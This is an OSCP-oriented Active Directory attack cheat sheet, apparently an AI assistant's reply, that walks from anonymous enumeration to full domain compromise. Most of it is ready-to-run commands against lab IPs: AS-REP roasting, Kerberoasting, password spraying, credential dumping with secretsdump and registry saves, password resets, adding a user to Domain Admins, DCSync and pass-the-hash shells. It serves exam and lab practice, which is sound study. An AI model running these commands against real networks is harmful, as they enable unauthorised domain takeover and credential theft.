
---

## 🔁 AD ATTACK DECISION FLOW (ENUM → ATTACK)

Think in layers:

1. **Network / SMB / LDAP reachable?**
    
2. **Do I have creds or not?**
    
3. **What privilege do I have?**
    
4. **What AD misconfig is exposed?**
    

---

# 🟦 PHASE 1 — ZERO CREDS ENUM (Pre-Auth Attacks)

### 🔹 Goal: Find users, domain, AS-REP roast, null sessions

---

## 🔸 1. SMB Null / Guest Enum

**When**: Port 445 open, no creds

```bash
smbclient -L //10.10.10.10 -N
crackmapexec smb 10.10.10.10 -u '' -p ''
```

If works → you may get:

- Domain name
    
- User list
    
- Shares
    

---

## 🔸 2. LDAP Anonymous Enum

**When**: 389 open, sometimes allows user dump

```bash
ldapsearch -x -H ldap://10.10.10.10 -b "DC=corp,DC=local"
```

Rare but gold.

---

## 🔸 3. Kerberos User Enum (No creds)

**When**: 88 open, want valid users

```bash
kerbrute userenum -d corp.local users.txt --dc 10.10.10.10
```

This gives **valid usernames**.

---

## 🔸 4. AS-REP Roast (No creds attack)

**When**: You have usernames, want hash without auth  
**Condition**: User has `Do not require preauth`

```bash
impacket-GetNPUsers corp.local/ -usersfile users.txt -dc-ip 10.10.10.10 -no-pass
```

If hash found → crack → creds → move to Phase 2.

---

# 🟨 PHASE 2 — VALID USER CREDS ENUM

Now you have **domain creds** (low priv usually).

---

## 🔸 5. Basic Domain Recon (FIRST THING ALWAYS)

```bash
crackmapexec smb 10.10.10.0/24 -u user -p pass --shares
crackmapexec smb 10.10.10.0/24 -u user -p pass --users
```

Check:

- Where creds work
    
- Who is local admin anywhere
    

---

## 🔸 6. LDAP Full Enum (Users, Groups, Computers)

**When**: Any valid domain creds

```bash
ldapdomaindump -u corp.local\\user -p pass 10.10.10.10
```

This gives:

- All users
    
- Groups
    
- Group memberships
    
- Admin groups
    

---

## 🔸 7. BloodHound (If allowed in lab / practice)

**When**: Need attack paths

```bash
bloodhound-python -u user -p pass -d corp.local -ns 10.10.10.10 -c all
```

In exam → often overkill, but useful if stuck.

---

# 🟥 PHASE 3 — AUTH ATTACKS (Password / Ticket Abuse)

Now decide based on **what enum shows**.

---

## 🔴 ATTACK 1 — Kerberoasting

**When**:

- You have user creds
    
- SPNs exist (service accounts)
    

### Find SPNs:

```bash
impacket-GetUserSPNs corp.local/user:pass -dc-ip 10.10.10.10 -request
```

If hash dumped → crack → usually service account → often **high priv**.

---

## 🔴 ATTACK 2 — Password Spray

**When**:

- Many users
    
- Guess common password
    

```bash
crackmapexec smb 10.10.10.10 -u users.txt -p 'Winter2024!' --continue-on-success
```

Gold in OSCP AD.

---

## 🔴 ATTACK 3 — NTLM Relay (Rare in OSCP)

Only if:

- SMB signing disabled
    
- You can coerce auth
    

Usually **not exam focus**.

---

# 🟩 PHASE 4 — PRIV ESC BASED ON GROUP / RIGHTS

This is where **real AD wins** happen.

After enum, look for:

---

## 🟢 Case 1 — You are Local Admin on a Machine

Check:

```bash
crackmapexec smb 10.10.10.20 -u user -p pass
```

If:

```
Pwned!
```

→ Dump creds:

```bash
impacket-secretsdump corp.local/user:pass@10.10.10.20
```

Then:

- Get hashes
    
- Get other user creds
    
- Maybe DA hash
    

---

## 🟢 Case 2 — You Have SeBackup / SeRestore / Backup Operators

**When**: Group shows `Backup Operators`

Dump SYSTEM + SAM:

```bash
reg save HKLM\SAM sam
reg save HKLM\SYSTEM system
impacket-secretsdump -sam sam -system system LOCAL
```

---

## 🟢 Case 3 — You Have GenericAll / WriteDACL / ResetPassword

Seen in BloodHound or LDAP dump.

### Reset password directly:

```bash
impacket-changepasswd corp.local/user:pass@targetuser newpass
```

Or via rpc:

```bash
net rpc password targetuser -U corp.local/user%pass -S 10.10.10.10
```

---

## 🟢 Case 4 — You Have AddMember Rights on Priv Group

```bash
net rpc group addmem "Domain Admins" user -U corp.local/admin%pass -S 10.10.10.10
```

Instant DA.

---

# 🟪 PHASE 5 — HIGH VALUE ATTACKS (Game Enders)

These are the **exam killers**.

---

## 🔥 ATTACK — DCSync

**When**:

- User in `Domain Admins`
    
- Or has `Replicating Directory Changes` rights
    

```bash
impacket-secretsdump corp.local/user:pass@10.10.10.10 -just-dc
```

Gets:

- krbtgt
    
- all hashes  
    → Full domain pwn.
    

---

## 🔥 ATTACK — Pass-the-Hash

**When**:

- You got NTLM hash
    
- SMB open
    

```bash
crackmapexec smb 10.10.10.20 -u admin -H aad3b435...:hash
```

Or shell:

```bash
impacket-psexec corp.local/admin@10.10.10.20 -hashes aad3b435...:hash
```

---

## 🔥 ATTACK — Golden Ticket (Rare in OSCP)

Only if:

- You got krbtgt hash
    

Usually unnecessary.

---

# 🧠 QUICK EXAM DECISION TABLE

|ENUM RESULT|WHAT TO TRY|
|---|---|
|No creds, 88 open|`kerbrute`, `GetNPUsers`|
|User creds only|`GetUserSPNs`, spray, CME enum|
|SPN found|Kerberoast|
|Local admin anywhere|`secretsdump`|
|Backup Operators|Dump SAM/SYSTEM|
|WriteDACL / Reset rights|Reset password|
|Replication rights|DCSync|
|Hash obtained|Pass-the-Hash|

---

# ⚡ OSCP REALITY CHECK (IMPORTANT)

From **real OSCP AD patterns**:

Most common wins:

1. **AS-REP Roast → Crack → Creds**
    
2. **Kerberoast → Crack → Service account DA**
    
3. **Local admin → secretsdump → reuse creds**
    
4. **Password spray → reused admin pass**
    
5. **DCSync at end**
    

Rare:

- NTLM relay
    
- Golden ticket
    
- Trust abuse
    

---

# 🧾 FINAL — MINI AD ENUM & ATTACK CHEAT FLOW

Save this mentally:

```text
445/389/88 open?
→ kerbrute
→ GetNPUsers
→ crack → creds

Have creds?
→ CME enum
→ ldapdomaindump
→ GetUserSPNs
→ spray

Local admin?
→ secretsdump
→ reuse hashes

Rights?
→ reset password / add group

Replication?
→ DCSync
→ win
```

---

If you want, next I can give you:

- **One-page AD OSCP command sheet (.md style)**
    
- **Typical 3-machine OSCP AD layout + how attacks chain**
    
- **Pivot + AD combined flow (ligolo + AD)**